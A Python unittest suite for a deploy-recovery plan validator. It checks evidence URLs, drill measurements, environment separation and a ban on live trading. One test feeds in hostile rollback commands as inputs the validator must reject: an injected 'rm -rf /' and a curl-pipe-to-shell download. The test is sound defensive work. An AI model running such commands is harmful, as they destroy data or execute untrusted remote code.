import unittest
from check_deploy_recovery import validate


class DeployRecoveryTests(unittest.TestCase):
    def plan(self, **overrides):
        base = {
            "schema": "osiris.deploy-recovery-plan.v1",
            "live_trading_authorized": False,
            "executes_commands": False,
            "environments": {
                "staging": {"rollback_command": "systemctl restart osiris-staging", "drill_status": "not_run"},
                "production": {"rollback_command": "systemctl restart osiris-prod", "drill_status": "not_run"},
            },
        }
        base.update(overrides)
        return base

    def test_dry_plan_passes_without_executing(self):
        self.assertEqual(validate(self.plan()), [])

    def test_live_trading_is_rejected(self):
        self.assertTrue(validate(self.plan(live_trading_authorized=True)))

    def test_passed_drill_needs_a_url(self):
        plan = self.plan()
        plan["environments"]["staging"]["drill_status"] = "passed"
        self.assertTrue(any("evidence_url" in error for error in validate(plan)))

    def test_passed_drill_rejects_invalid_evidence_urls(self):
        invalid = ("", " ", "http://example.org/run", "file:///tmp/report",
                   "https://", "https://example.org/with space",
                   "https://user:pass@example.org/report", "https://example.org:443/run",
                   "https://example.org/line\nfeed", 123, None)
        for url in invalid:
            with self.subTest(url=url):
                plan = self.plan()
                plan["environments"]["staging"].update(drill_status="passed", evidence_url=url)
                self.assertTrue(any("evidence_url" in e for e in validate(plan)))

    def passed_env(self):
        return {
            "drill_status": "passed",
            "evidence_url": "https://github.com/example/repo/actions/runs/123",
            "commit_sha": "a" * 40,
            "host_class": "github-hosted-ubuntu",
            "recovered_healthy": True,
            "evidence_sha256": "b" * 64, "candidate_commit": "a" * 40,
            "measured_rto_seconds": 120, "measured_rpo_seconds": 10,
            "independent_host": True, "host_fingerprint": "host-fingerprint-1",
        }

    def test_passed_drill_accepts_fully_bound_evidence_reference_only(self):
        plan = self.plan()
        plan["environments"]["staging"].update(self.passed_env())
        self.assertEqual(validate(plan), [])

    def passed(self):
        plan = self.plan()
        plan["environments"]["staging"].update(self.passed_env())
        return plan

    def test_passed_drill_accepts_measured_independent_evidence(self):
        self.assertEqual(validate(self.passed()), [])

    def test_passed_drill_url_alone_is_not_recovery_evidence(self):
        plan = self.plan()
        plan["environments"]["staging"].update(
            drill_status="passed", evidence_url="https://github.com/example/repo/actions/runs/123")
        errors = validate(plan)
        for needle in ("evidence_sha256", "candidate_commit", "measured_rto_seconds",
                       "measured_rpo_seconds", "independent_host", "host_fingerprint"):
            self.assertTrue(any(needle in e for e in errors), needle)

    def test_passed_drill_rejects_same_host_and_bad_measurements(self):
        for key, bad in (("independent_host", False), ("measured_rto_seconds", -1),
                         ("measured_rpo_seconds", float("inf")), ("evidence_sha256", "xyz")):
            plan = self.passed(); plan["environments"]["staging"][key] = bad
            self.assertTrue(validate(plan), (key, bad))

    def test_passed_drill_requires_commit_host_and_healthy_recovery(self):
        for field in ("commit_sha", "host_class", "recovered_healthy"):
            with self.subTest(missing=field):
                plan = self.plan()
                env = self.passed_env()
                del env[field]
                plan["environments"]["staging"].update(env)
                self.assertTrue(any(field in e for e in validate(plan)))
        for field, value in (("commit_sha", "abc123"), ("commit_sha", "A" * 40),
                             ("host_class", "  "), ("recovered_healthy", 1),
                             ("recovered_healthy", False)):
            with self.subTest(field=field, value=value):
                plan = self.plan()
                env = self.passed_env()
                env[field] = value
                plan["environments"]["staging"].update(env)
                self.assertTrue(any(field in e for e in validate(plan)))

    def test_unpassed_drill_must_not_carry_stale_evidence(self):
        for status in ("not_run", "failed"):
            with self.subTest(status=status):
                plan = self.plan()
                plan["environments"]["production"].update(
                    drill_status=status, evidence_url="https://example.org/run")
                self.assertTrue(any("evidence fields" in e for e in validate(plan)))

    def test_unknown_environment_rejected(self):
        plan = self.plan()
        plan["environments"]["prod"] = dict(plan["environments"]["production"])
        self.assertTrue(any("unknown environment" in e for e in validate(plan)))


    def test_staging_and_production_must_be_separated(self):
        plan = self.plan()
        plan["environments"]["production"]["rollback_command"] = \
            plan["environments"]["staging"]["rollback_command"]
        self.assertTrue(validate(plan))

        plan = self.plan()
        plan["environments"]["staging"]["rollback_command"] = \
            "systemctl restart osiris-prod"
        self.assertTrue(any("staging" in e for e in validate(plan)))

        plan = self.plan()
        plan["environments"]["extra"] = dict(plan["environments"]["staging"])
        self.assertTrue(validate(plan))

    def test_rollback_command_must_be_single_safe_command(self):
        for command in ("systemctl restart osiris-staging; rm -rf /",
                        "curl https://example.org/staging | sh",
                        "true"):
            plan = self.plan()
            plan["environments"]["staging"]["rollback_command"] = command
            self.assertTrue(validate(plan), command)

    def test_same_evidence_url_cannot_cover_both_environments(self):
        plan = self.plan()
        for env in plan["environments"].values():
            env.update(drill_status="passed",
                       evidence_url="https://github.com/example/repo/actions/runs/1")
        self.assertTrue(any("evidence_url" in e for e in validate(plan)))


if __name__ == "__main__":
    unittest.main()
